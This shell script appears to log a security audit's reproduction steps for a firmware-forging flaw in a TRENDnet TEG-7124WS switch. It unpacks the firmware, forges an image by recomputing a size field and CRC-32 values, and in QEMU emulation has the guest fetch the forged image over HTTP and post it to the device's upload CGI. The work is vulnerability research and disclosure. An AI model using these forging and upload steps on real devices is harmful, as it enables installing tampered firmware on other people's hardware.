#!/bin/sh
# B12-27 — commands actually executed on the Tsinghua server (scratch under <report_dir>/_work, removed afterwards).
export PATH=$HOME/.local/go/bin:$HOME/.conda/envs/iotverify/bin:$PATH
R=$HOME/FirmwareUpdateAudit/cve_reports/TRENDnet/TEG-7124WS__B12-27
FW=$HOME/FirmwareUpdateAudit/downloads/batch_12/trendnet/TEG-7124WS_FW_1.00.02.zip

# ---- 1. unpack (read-only on the firmware)
sha256sum "$FW"                                   # d1be3433813d88f063d89e6368a3087dfaa28a5e42b22762409c4e3e9d55cee4
mkdir -p "$R/_work/unpack" && cd "$R/_work/unpack"
unzip -o -q "$FW" -d zip
python3 -c 'import sys; d=open(sys.argv[1],"rb").read(); open(sys.argv[2],"wb").write(d[64:])' zip/TEG-7124WS_v1.00.02.imag payload.tar
mkdir tar && tar -xf payload.tar -C tar
python3 -c 'import sys,lzma; d=open(sys.argv[1],"rb").read(); open(sys.argv[2],"wb").write(lzma.decompress(d[64:], format=lzma.FORMAT_ALONE))' tar/image/series_vmlinux.bix vmlinux.bin
python3 -c 'import sys,zlib; d=open(sys.argv[1],"rb").read(); open(sys.argv[2],"wb").write(zlib.decompressobj(31).decompress(d[0x41A8E8:]))' vmlinux.bin initramfs.cpio
mkdir rootfs && (cd rootfs && cpio -idm --no-absolute-filenames < ../initramfs.cpio)

# ---- 2. forge an image (only filesize + two CRC-32 values are recomputed)
python3 "$R/poc/make_forged_image.py" zip/TEG-7124WS_v1.00.02.imag "$R/_work/forged"

# ---- 3. Level 2: the vendor's own image tool under qemu-user
mkdir -p "$R/_work/ci_forged"
qemu-mips -L rootfs rootfs/bin/CreateImage -g 09600001 -d "$R/_work/forged/forged.imag" -o "$R/_work/ci_forged"; echo "exit=$?"
cat "$R/_work/ci_forged/file_info.txt"
# negative control: same image, one payload byte flipped
python3 -c 'import sys; d=bytearray(open(sys.argv[1],"rb").read()); d[64+4096]^=1; open(sys.argv[2],"wb").write(d)' "$R/_work/forged/forged.imag" "$R/_work/forged/forged_bad.imag"
mkdir -p "$R/_work/ci_bad"
qemu-mips -L rootfs rootfs/bin/CreateImage -g 09600001 -d "$R/_work/forged/forged_bad.imag" -o "$R/_work/ci_bad"; echo "exit=$?"

# ---- 4. Level 1: full-system QEMU (IotAgentQemu live harness, mipseb malta)
#   guest kernel: ~/datasets/kernels/mipseb/vmlinux-4.19.0-21-4kc-malta ; guest RAM 512 MiB
#   qemu: qemu-system-mips -M malta -cpu 24Kf -m 512 -nographic -kernel <kernel> -initrd <vendor rootfs + harness init>
#         -append "console=ttyS0 rdinit=/init rootfstype=ramfs" -nic user,model=pcnet,net=192.168.0.0/24,host=192.168.0.2,
#         hostfwd=tcp:127.0.0.1:<port>-192.168.0.1:8000
#   daemons started by the harness with the vendor command lines: /bin/ubusd ; /bin/uhttpd -p 8000 -h /www -u /api -a b -X d
#   the exact argv of the run is recorded in level1_transcript.txt ("qemu argv: ...")
cd "$HOME/IotAgentQemu"
~/.conda/envs/iotverify/bin/python "$R/poc/emu_web_poc.py" \
    --rootfs "$R/_work/unpack/rootfs" --work "$R/_work/emu" \
    --forged "$R/_work/forged/forged.imag" --vendor-imag "$R/_work/unpack/zip/TEG-7124WS_v1.00.02.imag" \
    --log "$R/_work/evidence/level1_run"

#   what the driver does inside the guest (verbatim in level1_transcript.txt):
#     printf 'SERIES_MAGIC:09600001\nSERIES_NAME:TEG-RTL93xx\nMAGIC_NUMBER:0x60520003\n' > /tmp/Env_Info.txt
#     mkdir -p /tmp/cgi /tmp/app /tmp/upgrade
#     /bin/curl -s -o /tmp/forged.imag http://192.168.0.2:<fixture port>/forged.imag      # plaintext HTTP, no credentials
#     QUERY_STRING=image_upload REQUEST_METHOD=POST CONTENT_TYPE='multipart/form-data; boundary=B1227POC' \
#       CONTENT_LENGTH=$(stat -c %s /tmp/body.bin) /www/cgi-bin/data.cgi < /tmp/body.bin
#     QUERY_STRING=image_check REQUEST_METHOD=POST CONTENT_TYPE=application/x-www-form-urlencoded \
#       CONTENT_LENGTH=0 /www/cgi-bin/data.cgi < /dev/null
#     then the same for /bad.imag (one payload byte flipped) and /v.imag (genuine vendor image)
